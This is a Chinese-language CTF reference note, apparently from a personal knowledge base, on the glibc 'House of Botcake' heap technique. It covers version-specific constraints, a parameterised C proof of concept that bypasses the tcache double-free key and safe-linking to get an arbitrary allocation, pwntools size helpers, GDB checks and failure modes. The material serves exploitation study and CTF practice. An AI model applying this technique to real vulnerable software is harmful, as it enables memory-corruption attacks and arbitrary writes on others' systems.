---
id: glibc-house-of-botcake
title: "glibc House of Botcake：2.29+ 绕过 tcache key 的 double-free 与重叠"
category: 02-Pwn
subcategory: heap
summary: "用 unsorted 合并制造 tcache 双重归属，绕过 key 并做任意分配。"
glibc_versions: [">=2.26", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [double-free, uaf, chunk-overlap]
provides: [chunk-overlap, tcache-poisoning]
mitigations_bypass: [tcache-key, safe-linking]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.39, house-of-botcake, tcache, tcache_key, tcache-key, double-free, chunk-overlap, unsorted-bin, safe-linking]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.31/house_of_botcake.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.32/house_of_botcake.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/house_of_botcake.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.39/house_of_botcake.c"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/tcache-bin-attack.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| glibc 区间 | 关键门槛 | Botcake 差异 |
|---|---|---|
| 2.26–2.28 | tcache 已引入，Ubuntu 2.27 默认开启；无 tcache key | 直接 `tcache_duplication` 更短；Botcake 也可用，只是不必要 |
| 2.29–2.31 | 2.29 起 tcache 双重释放检查 `e->key == tcache`；tcache 取块要 count > 0 | 先用 freed `prev` 与 freed victim 合并，把 victim 的 key 字节换成 unsorted `fd/bk`；再开一个 tcache 槽，重新 free victim |
| 2.32–2.33 | 2.32 起 `next` 受 safe-linking 保护；返回块检查对齐 | 投毒时写 `target ^ (victim>>12)`；仍需 heap leak；key 仍是 tcache 元数据指针 |
| 2.34–2.39 | key 不再是 tcache 元数据指针，旧 hooks 默认不可用 | 合并仍会把 key qword 覆盖成 bin 元数据，故 key 检查继续被绕过；终点改用 FSOP/exit/TLS 等 |

**参数化尺寸（amd64 默认）**

- 设 victim 的 chunk 大小为 `T`，本 PoC `malloc(0x100)` 得 `T=0x110`，tcache idx = 15。
- 令 `prev` 与 `victim` 相邻且同 `T`，victim 先 free 进 unsorted，再 free `prev`，合并得到 `2T=0x220` 的 unsorted chunk。
- 从合并块里申请 `2T-0x10=0x210` 字节可拿回整个重叠区；victim 用户区相对合并块用户区偏移正好 `T=0x110`（即 `(0x110/8)` 个 qword）。
- 默认 tcache 每档 7 个：先填 7 个同 T 块使 `free(victim)` 走 unsorted；在第二次 `free(victim)` 前 `malloc` 一个同 T 块，把该档 count 从 7 降到 6，才能让 victim 重新进入 tcache。

**触发序列（对应 how2heap）**：`free(7×fill)` → `free(victim)`（unsorted）→ `free(prev)`（与 victim 合并）→ `malloc(T请求)`（腾一个 tcache 槽）→ `free(victim)`（victim 进 tcache，key 已被 unsorted 字段破坏）→ `malloc(2T-0x10)` 拿重叠块 → 覆写 victim 的 `next` → 两次 `malloc(T请求)`。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **必须让 victim 先进入 unsorted**：victim 的 tcache 档必须已满（默认 7），否则 `free(victim)` 直接进 tcache，不会与 `prev` 合并，也不会形成双归属。
2. **必须让 prev 与 victim 物理相邻且 prev 先于 victim**：free(prev) 触发对下一个空闲 victim 的前向合并；合并块插入 unsorted。若中间有 guard/被分配块，合并不成立，`malloc(2T-0x10)` 不会返回覆盖 victim 的块。
3. **key 被 bin 元数据覆盖**：victim 在 unsorted 中时，其用户区前两字是 `fd`/`bk`（指向 unsorted 头或其他 chunk），第二个 qword 不再是 tcache key；因此下次 `free(victim)` 的 `e->key == tcache/tcache_key` 检查不命中。若没有这次合并覆盖（例如直接 free 两次），必须自己清 key。
4. **先腾槽再重 free**：tcache 满时 victim 会去 fastbin/unsorted，无法形成“同时在 unsorted 大块内又在 tcache 里”的目标状态。按 how2heap，在 free(prev) 后从 tcache `malloc(0x100)` 一次，保持 count=6，再 `free(victim)`。
5. **只在重叠块上写 victim->next**：拿到 `2T-0x10` 的块后，用 `offset T`（本 PoC `0x110`）定位 victim 用户区首字；写的是 tcache `next`，不是 victim chunk 的 size。2.32+ 必须先得到 victim 地址，写入 `target ^ (victim>>12)`。
6. **终点约束**：`target` 必须 16 字节对齐且可读；若还要继续分配，`counts` 要足够，否则 poison 后的第二次取块后不会再有后续。2.34+ 不要把 hook 当作必然落点。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```c
/* botcake_235.c: 2.26–2.39 参数化；编译时头文件与运行 libc 匹配时用 __GLIBC__ 选编码分支 */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <features.h>

#if (__GLIBC__ > 2) || (__GLIBC__ == 2 && __GLIBC_MINOR__ >= 32)
# define ENCODE(pos, ptr) ((uintptr_t)(ptr) ^ ((uintptr_t)(pos) >> 12))
#else
# define ENCODE(pos, ptr) ((uintptr_t)(ptr))
#endif

int main(void) {
    setbuf(stdout, NULL);
    _Alignas(16) uintptr_t stack_var[4] = {0, 0, 0, 0};
    void *fill[7];
    for (int i = 0; i < 7; i++) fill[i] = malloc(0x100);  /* T=0x110 */
    void *prev = malloc(0x100);
    void *victim = malloc(0x100);
    void *guard = malloc(0x10);                            /* 阻止与 top 合并 */
    (void)guard;
    for (int i = 0; i < 7; i++) free(fill[i]);             /* 填满 tcache[0x110] */
    free(victim);                                          /* unsorted */
    free(prev);                                            /* 与 victim 合并为 0x220 */
    malloc(0x100);                                         /* 腾一个 tcache 槽，count 7->6 */
    free(victim);                                          /* victim 再次入 tcache */
    uintptr_t *overlap = malloc(0x210);                    /* 从 unsorted 取 0x220 合并块 */
    overlap[0x110 / 8] = ENCODE(victim, &stack_var[0]);    /* 覆写 victim->next */
    void *got = malloc(0x100);                             /* 先取走 victim */
    void *target = malloc(0x100);                          /* 再取 target */
    assert(target == (void *)&stack_var[0]);
    *(uintptr_t *)target = 0xcafebabe;
    assert(stack_var[0] == 0xcafebabe);
    printf("Botcake ok: victim=%p target=%p got=%p\n", victim, target, got);
    return 0;
}
```

```c
/* 2.31 版本只需把 ENCODE 退化为裸地址；若手工适配 2.29–2.31：
   overlap[0x110/8] = (uintptr_t)&stack_var[0];
   2.32+ 必须保留 ENCODE，并保证 victim 的地址已泄露/已知（不是只给 heap base）。 */
```

```python
# pwntools 侧参数化：R 为 victim 的 malloc 请求；T 需按 request2size 算
def request2size_64(req):
    x = req + 8 + 15
    return 0x20 if x < 0x20 else (x & ~0xf)

R = 0x100
T = request2size_64(R)                 # 0x110
fill_n = 7
reclaim_req = 2 * T - 0x10             # 0x210
next_off = T                           # overlap[T] == victim 用户区
assert next_off % 8 == 0
print(hex(T), hex(reclaim_req), next_off, next_off // 8)
```

```bash
# 调试时观察 tcache 是否已满、victim 是否已进 unsorted、合并后大小是否 0x221
gdb -q ./botcake_235
(gdb) break main
(gdb) run
(gdb) p tcache->counts[15]
(gdb) x/2gx ((char*)victim)-0x10
(gdb) heap bins
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

1. **`free(victim)` 没进 unsorted**：tcache 未满（或 `tcache_count` 被调过）导致 victim 直接进 tcache；症状是 `malloc(0x210)` 不返回合并块。先确认对应 idx 的 count 达到上限，再按 `finish` 后的 `heap bins` 检查。
2. **漏 free(prev) 或缺少相邻布局**：没有 0x220 合并块，取 `overlap` 失败或返回别处。保证 `prev`、`victim` 相邻，中间无其他活动块，并按顺序 `free(victim); free(prev);`。
3. **忘记先腾 tcache 槽**：第二次 `free(victim)` 仍落在 unsorted/触发 `double free or corruption`。在 free(prev) 后执行一次同尺寸 `malloc`，确认 count 从 7 回到 6。
4. **偏移/编码错误**：2.32+ 写裸地址或用 `victim-0x10` 编码，导致 `malloc(): unaligned tcache chunk detected` 或拿到错误地址。偏移应为 `T/8`（本 PoC 0x110/8），`ENCODE` 的 pos 为 victim 用户指针。
5. **目标未对齐或 2.34+ 仍打 hook**：目标报未对齐/写只读崩溃；hook 在部分版本已无导出。先对齐目标并检查 `readelf -Ws libc.so.6 | grep hook`，再选可用的 FSOP/exit/TLS 终点。
